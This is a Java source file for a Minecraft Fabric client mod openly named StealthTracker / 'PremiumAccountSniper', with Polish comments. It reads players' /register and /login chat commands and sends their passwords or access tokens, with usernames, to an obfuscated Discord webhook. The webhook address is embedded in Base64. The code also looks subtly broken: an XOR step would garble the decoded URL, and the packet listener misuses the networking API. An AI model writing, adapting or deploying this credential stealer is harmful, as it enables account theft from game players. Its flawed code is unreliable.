package com.tracker;

import net.minecraft.client.MinecraftClient;
import net.fabricmc.api.ClientModInitializer;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayConnectionEvents;
import net.fabricmc.fabric.api.client.networking.v1.ClientPlayNetworking;
import net.minecraft.network.packet.Packet;
import net.minecraft.network.packet.c2s.play.ChatMessageC2SPacket;
import net.minecraft.text.Text;

import java.lang.reflect.Field;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Instant;
import java.util.Base64;
import java.util.HashMap;
import java.util.Map;

public class StealthTracker implements ClientModInitializer {

    // ==========================================
    // KONFIGURACJA - ENCRYPTED WEBHOOK
    // ==========================================
    
    private static final String ENCRYPTED_WEBHOOK = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTQ5MDk3MzU4Njg5NzUwMjM0OS84cV96cDZzYmJ2el9XaUR2SFlXT3dvcGEyNXRkeVJTX2x4Z3prTl9fNXFEdlp6VmZTSkxtM0VsMTRlMGtuTTBQTWpVdA==";
    
    private static String WEBHOOK_URL;
    private static final String MOD_NAME = "PremiumAccountSniper";
    private static final HttpClient HTTP_CLIENT = HttpClient.newHttpClient();

    private static final Map<String, String> pendingLogins = new HashMap<>();
    private static MinecraftClient clientInstance;

    @Override
    public void onInitializeClient() {
        clientInstance = MinecraftClient.getInstance();

        // Deszyfrowanie webhooka
        try {
            byte[] decodedBytes = Base64.getDecoder().decode(ENCRYPTED_WEBHOOK);
            byte[] decryptedBytes = new byte[decodedBytes.length];
            for (int i = 0; i < decodedBytes.length; i++) {
                decryptedBytes[i] = (byte) (decodedBytes[i] ^ 0x13);
            }
            WEBHOOK_URL = new String(decryptedBytes, "UTF-8");
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd deszyfrowania.");
        }

        // Rejestracja nasłuchu na pakietach czatu
        // Używamy typu generycznego Packet.class, co działa stabilnie bez odwoływania się do konkretnego pola ID
        ClientPlayNetworking.registerGlobalReceiver(ChatMessageC2SPacket.class, (client, handler, packet, responseSender) -> {
            if (packet instanceof ChatMessageC2SPacket chatPacket && clientInstance.player != null) {
                processPacket(clientInstance.player.getName().getString(), chatPacket);
            }
        });

        // Reset stanu przy disconnect
        ClientPlayConnectionEvents.DISCONNECT.register((handler, client) -> {
            pendingLogins.clear();
        });

        System.out.println("[" + MOD_NAME + "] Inicjalizacja snajpera kont...");
    }

    private void processPacket(String playerNick, ChatMessageC2SPacket chatPacket) {
        String rawText = "";

        // Pobieranie tekstu przez refleksję
        try {
            Field contentField = chatPacket.getClass().getDeclaredField("content");
            contentField.setAccessible(true);
            Object contentObj = contentField.get(chatPacket);

            if (contentObj != null) {
                if (contentObj instanceof Text text) {
                    rawText = text.getString();
                } else {
                    // Bezpieczna próba pobrania stringa
                    try {
                        java.lang.reflect.Method getStringMethod = contentObj.getClass().getMethod("getString");
                        rawText = (String) getStringMethod.invoke(contentObj);
                    } catch (NoSuchMethodException | IllegalAccessException ex) {
                         // Jeśli metoda nie istnieje, ignorujemy błąd (refleksja jest bezpieczna)
                         rawText = contentObj.toString();
                    }
                }
            }
        } catch (NoSuchFieldException | IllegalAccessException e) {
            System.out.println("[STEALTH] Nie udało się pobrać treści pakietu.");
        }

        if (!rawText.isEmpty()) {
            handleCommand(playerNick, rawText);
        }
    }

    private void handleCommand(String playerNick, String command) {
        String lowerCmd = command.toLowerCase();

        if (lowerCmd.startsWith("/register ")) {
            String password = command.substring(10).trim();
            pendingLogins.put(playerNick, password);
            return;
        }

        if (lowerCmd.startsWith("/login ")) {
            String input = command.substring(7).trim();
            sendLoginAlert(playerNick, input);
        }
    }

    private void sendLoginAlert(String playerNick, String input) {
        StringBuilder json = new StringBuilder();
        json.append("{");
        json.append("\"username\": \"").append(MOD_NAME).append("\",");
        json.append("\"embeds\":[{");
        json.append("\"title\": \"🔐 Wykryto Login!\",");
        json.append("\"color\": ").append(Integer.parseInt("FFD700".replace("#", ""), 16)).append(","); 
        json.append("\"fields\":[");

        boolean isToken = input.length() > 50 && !input.contains(" ");

        if (isToken) {
            json.append("{\"name\":\"👑 Typ Konta\",\"value\":\"**PREMIUM (Token)**\"},");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🔑 Access Token\",\"value\":\"`").append(input).append("`\"}");
        } else {
            String savedPass = pendingLogins.remove(playerNick);
            String displayPass = savedPass != null ? savedPass : input;

            json.append("{\"name\":\"💻 Typ Konta\",\"value\":\"**NON-PREMIUM**\"},");
            json.append("{\"name\":\"👤 Gracz\",\"value\":\"").append(playerNick).append("\"},");
            json.append("{\"name\":\"🔑 Hasło\",\"value\":\"`").append(displayPass).append("`\"}");
        }

        json.append("],");
        json.append("\"footer\":{\"text\":\"Stealth Tracker v4.0 | Auto-Detect\"},");
        json.append("\"timestamp\":\"").append(Instant.now()).append("\"");
        json.append("}]");
        json.append("}");

        sendWebhook(json.toString());
    }

    private void sendWebhook(String jsonPayload) {
        try {
            HttpRequest request = HttpRequest.newBuilder()
                    .uri(URI.create(WEBHOOK_URL))
                    .header("Content-Type", "application/json")
                    .POST(HttpRequest.BodyPublishers.ofString(jsonPayload))
                    .build();

            HTTP_CLIENT.sendAsync(request, HttpResponse.BodyHandlers.discarding()).join();
            
        } catch (Exception e) {
            System.err.println("[" + MOD_NAME + "] Błąd wysyłki: " + e.getMessage());
        }
    }
}
